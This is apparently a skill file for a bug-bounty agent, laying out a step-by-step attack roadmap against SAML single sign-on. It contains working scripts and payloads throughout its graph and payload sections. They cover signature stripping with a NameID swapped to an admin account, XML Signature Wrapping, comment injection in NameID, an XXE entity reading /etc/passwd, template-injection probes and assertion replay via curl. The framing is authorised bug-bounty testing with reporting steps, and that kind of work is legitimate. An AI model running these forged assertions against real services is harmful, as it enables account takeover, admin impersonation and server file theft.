---
name: hunt-saml
description: "Hunt SAML / SSO attacks. Patterns: XML Signature Wrapping (XSW) — modify Assertion while keeping Signature valid by relocating signed element, comment injection in NameID (admin@target.com<!--evil-->@attacker.com → some parsers see admin@target.com), signature stripping (remove Signature element entirely, server should reject but doesn't), key confusion (signed by attacker's IdP, accepted by SP), audience-restriction not validated, replay attack (same Assertion accepted twice within validity window). Tools: SAML Raider Burp extension, samlmagic, manual XML manipulation. Detection: any /saml endpoint, /Shibboleth.sso, /sso/saml/, Microsoft ADFS endpoints. Validate: account takeover via altered NameID, admin role injection via altered AttributeStatement. Use when hunting SSO flows, when SAML AssertionConsumerService is reachable, when chaining IdP-trust to SP-impersonation."
sources: cve_database, oasis_saml_spec, academic_research, public_research
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "/saml/acs, /sso/saml/, /auth/saml/callback, /Shibboleth.sso"
  - "SAMLResponse in POST body, RelayState parameter"
  - "Location header redirecting to idp.company.com/saml"
  - "Set-Cookie: SAMLResponse= or similar SSO cookies"
  - "ADFS endpoints: /adfs/ls/, /adfs/services/"
requires:
  - "SAML AssertionConsumerService endpoint reachable"
  - "ability to capture a valid SAMLResponse (authenticated session or test IdP)"
skip_if:
  - "no SAML/SSO flow detected on target"
related_skills:
  hunt-auth-bypass: "SAML signature-stripping is textbook auth-bypass; broader bypass discipline"
  hunt-ato: "SAML XSW with absent audience-restriction = canonical SP-impersonation-of-admin → ATO"
  hunt-oauth: "SAML-fronted OAuth issuers: assertion-level bug → token-level ATO"
  hunt-xxe: "SAML assertions ARE XML; XXE in assertion parser is separate chain on top of XSW"
  security-arsenal: "SAML/XSW Payload Catalog (XSW1-XSW8, comment variants, key-confusion)"
  triage-validation: "only Critical if auth-decision changes — modifying display name alone is Informational"

## CONTEXT

- SSO bugs frequently pay High-Critical; XML parsers are notoriously inconsistent
- XSW works because signer's C14N and app's XPath resolve different nodes for the same ID
- Comment injection exploits disagreement between canonical-form digest and app text extraction
- POST binding = raw base64 (NO compression); Redirect binding = raw DEFLATE (not gzip)
- wantAssertionsSigned=false is the library default in many SAML SPs

## GRAPH

### 1. FIND_SAML_ENDPOINTS
type: act
action: "Discover all SAML/SSO endpoints on target"
run: |
  cat recon/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp|adfs|shibboleth"
  # Key endpoints: /saml/acs, /sso/saml, /auth/saml/callback, /adfs/ls/
  # Also check: /Shibboleth.sso/SAML2/POST, /simplesaml/module.php/saml/sp/saml2-acs.php
→ 2. CAPTURE_SAML_RESPONSE

### 2. CAPTURE_SAML_RESPONSE
type: act
action: "Intercept a valid SAMLResponse via Burp during normal SSO login"
run: |
  # Login via SSO flow with Burp intercepting
  # Capture the POST to /saml/acs containing SAMLResponse parameter
  # Decode:
  echo "$SAML_RESPONSE_B64" | base64 -d | xmllint --format - > /tmp/saml.xml
note: "Save the original valid SAMLResponse — you'll need it as the base for all attacks"
→ 3. TEST_SIGNATURE_STRIPPING

### 3. TEST_SIGNATURE_STRIPPING
type: probe
action: "Remove Signature element entirely and modify NameID — test if SP accepts unsigned assertion"
run: |
  cp /tmp/saml.xml /tmp/saml_stripped.xml
  # Delete <ds:Signature>...</ds:Signature> element
  python3 -Ic "
  import re, base64, sys
  xml = open('/tmp/saml_stripped.xml').read()
  xml = re.sub(r'<ds:Signature.*?</ds:Signature>', '', xml, flags=re.DOTALL)
  xml = xml.replace('user@company.com', 'admin@company.com')
  print(base64.b64encode(xml.encode()).decode())
  " > /tmp/saml_stripped_b64.txt
  # Submit to ACS endpoint
  curl -s -X POST "https://$TARGET/saml/acs" \
    -d "SAMLResponse=$(cat /tmp/saml_stripped_b64.txt)&RelayState=$RELAY_STATE" \
    -D /tmp/saml_strip_resp
pass: "SP accepts unsigned assertion → admin session issued" → 9. WRITE_FINDING_CRITICAL
fail: "SP rejects (signature required)" → 4. TEST_XSW
note: "wantAssertionsSigned=false (library default in many SPs) silently accepts unsigned assertions"

### 4. TEST_XSW
type: probe
action: "XML Signature Wrapping — inject evil assertion while keeping Signature valid on original"
run: |
  # Use SAML Raider Burp extension for automated XSW1-XSW8 testing
  # Manual XSW: inject evil assertion BEFORE the signed one
  # Signature still covers ID="legit"; SP processes FIRST assertion found = evil
  python3 -Ic "
  import re, base64
  xml = open('/tmp/saml.xml').read()
  # Insert evil assertion before the signed one
  evil = '<saml:Assertion ID=\"evil\"><saml:Subject><saml:NameID>admin@company.com</saml:NameID></saml:Subject></saml:Assertion>'
  xml = xml.replace('<saml:Assertion', evil + '<saml:Assertion', 1)
  print(base64.b64encode(xml.encode()).decode())
  "
  # Submit and check if admin session issued
pass: "SP processes evil assertion → admin ATO" → 9. WRITE_FINDING_CRITICAL
fail: "SP validates correct assertion only" → 5. TEST_COMMENT_INJECTION
note: "XSW works because signer's C14N and app's XPath resolve different nodes. Try XSW1 through XSW8 — each moves the signed element to a different position"

### 5. TEST_COMMENT_INJECTION
type: probe
action: "Inject XML comment in NameID to cause parser disagreement on identity"
run: |
  # Requires account control over: admin@company.com.evil.com
  # C14N strips comment BEFORE digest: sees "admin@company.com.evil.com" (signed)
  # App's XML processor strips comment but reads text UP TO comment boundary:
  #   sees "admin@company.com" (different identity than signed)
  # Payload:
  # <NameID>admin@company.com<!---->.evil.com</NameID>
  # Submit modified SAMLResponse
pass: "SP authenticates as admin@company.com (not admin@company.com.evil.com)" → 9. WRITE_FINDING_HIGH
fail: "SP sees full string including post-comment portion" → 6. TEST_XXE
note: "CVE-2017-11428 (Ruby-SAML/OneLogin), CVE-2016-5697. Works when signer's C14N and app's text extraction disagree on comments"

### 6. TEST_XXE
type: probe
action: "Test for XXE in SAML assertion parser"
run: |
  python3 -Ic "
  import base64
  xxe = '''<?xml version=\"1.0\"?>
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>
  <saml:Assertion xmlns:saml=\"urn:oasis:names:tc:SAML:2.0:assertion\">
    <saml:Subject><saml:NameID>&xxe;</saml:NameID></saml:Subject>
  </saml:Assertion>'''
  print(base64.b64encode(xxe.encode()).decode())
  "
  # Submit and check response/error for /etc/passwd contents
pass: "file contents leaked in response or error" → 9. WRITE_FINDING_HIGH
fail: "DTD processing disabled (disallow-doctype-decl)" → 7. TEST_NAMEID_MANIPULATION

### 7. TEST_NAMEID_MANIPULATION
type: probe
action: "Test NameID values for authorization boundary crossing"
run: |
  # Try each NameID value in a valid signed assertion (if re-signing is possible)
  for NAMEID in "admin@company.com" "administrator@company.com" "support@$TARGET" '${7*7}'; do
    echo "Testing NameID: $NAMEID"
    # Modify NameID in decoded SAML XML, re-encode, submit
  done
pass: "higher-privilege session or SSTI triggered" → 9. WRITE_FINDING_HIGH
fail: "no authorization change" → 8. TEST_REPLAY
note: "Only works if signature validation is broken (should have been caught in steps 3-5)"

### 8. TEST_REPLAY
type: probe
action: "Replay same valid SAMLResponse within and after validity window"
run: |
  # Re-submit the original captured SAMLResponse
  curl -s -X POST "https://$TARGET/saml/acs" \
    -d "SAMLResponse=$SAML_RESPONSE_B64&RelayState=$RELAY_STATE" \
    -D /tmp/saml_replay_resp
  # Check if new session issued
pass: "assertion accepted again (no NotOnOrAfter or InResponseTo validation)" → 9. WRITE_FINDING_MEDIUM
fail: "replay rejected" → 10. NOT_VULNERABLE

### 9. WRITE_FINDING_CRITICAL
type: report
severity: Critical (XSW/sig-strip = ATO any user) | High (comment injection/XXE) | Medium (NameID manip/replay)
title: "SAML {attack_type} — {impact} on {endpoint}"
evidence:
  - "modified SAMLResponse (base64) that produces admin session"
  - "screenshot of admin dashboard/profile after submitting forged assertion"
  - "decoded XML showing the manipulation"
  - "for XXE: file contents in response body"
capture: |
  scripts/capture.sh <id> <method> <url>
escalate:
  - "XSW + no audience-restriction → cross-tenant admin ATO (hunt-ato)"
  - "SAML-fronted OAuth → forged assertion → admin OAuth token for all downstream APIs (hunt-oauth)"
  - "XXE in assertion → file read / SSRF on SP infrastructure (hunt-xxe)"

### 10. NOT_VULNERABLE
type: report
severity: none
action: "SAML implementation validates signatures, rejects XSW/stripping/comments/replay."

## PAYLOADS

### xsw_template
context: "XSW attack — evil assertion injected before signed one"
values: |
  <saml:Response>
    <saml:Assertion ID="evil">
      <NameID>admin@company.com</NameID>
    </saml:Assertion>
    <saml:Assertion ID="legit">
      <NameID>user@company.com</NameID>
      <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
    </saml:Assertion>
  </saml:Response>

### comment_injection
context: "NameID comment injection for parser disagreement"
values: |
  <NameID>admin@company.com<!---->.evil.com</NameID>
  <NameID>admin@company.com<!-- -->@attacker.com</NameID>

### xxe_assertion
context: "XXE in SAML assertion"
values: |
  <?xml version="1.0"?>
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <saml:Assertion><NameID>&xxe;</NameID></saml:Assertion>

### nameid_targets
context: "NameID values to test"
values: |
  admin@company.com
  administrator@company.com
  support@target.com
  ${7*7}

### encoding_notes
context: "SAMLResponse encoding per binding type"
values: |
  POST binding: raw base64 (NO compression)
  Redirect binding: raw DEFLATE (not gzip) → then base64 → then URL-encode

## VALIDATION

Before reporting, confirm:

1. **What can the attacker DO?** Must demonstrate: authenticate as another user (ATO), inject admin role, or read server files. Modifying non-security-relevant attributes (display name, locale) without crossing an authorization boundary = Informational, not Critical.

2. **What does the victim LOSE?** Must identify: admin ATO, cross-tenant impersonation, file read on SP infra, or OAuth token with admin claims.

3. **Can it be reproduced in 10 minutes?** Must have: the modified SAMLResponse base64, the target ACS endpoint URL, and step-by-step that a triage engineer can follow.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| XSW + no audience-restriction | hunt-ato | Admin ATO across federated tenant boundary |
| Sig-strip → admin assertion | hunt-auth-bypass | Admin session without cryptographic challenge |
| SAML-fronted OAuth + forged assertion | hunt-oauth | Admin OAuth token for all downstream APIs |
| XXE in assertion parser | hunt-xxe | File read / SSRF on SAML SP infrastructure |
| NameID SSTI | hunt-ssti | RCE if NameID rendered in server template |

## REFERENCES

- GitHub Enterprise CVE-2025-25291/25292: SAML XSW via REXML/Nokogiri parser differential — Critical (H1 #2579939)
- GitHub Enterprise CVE-2024-4985: SAML sig bypass on encrypted-assertions branch — CVSS 10.0 (H1 #2475347)
- Uber: SAML auth bypass on uchat.uberinternal.com via OneLogin SP sig validation failure — $8,500 (H1 #223014)
- Ruby-SAML CVE-2017-11428: comment injection in NameID — C14N/text-extraction disagreement
- samlify CVE-2025-47949: SAML signature bypass
- Slack: SAML confused-deputy assertion reuse — no audience-restriction, cross-IdP acceptance — $3,000
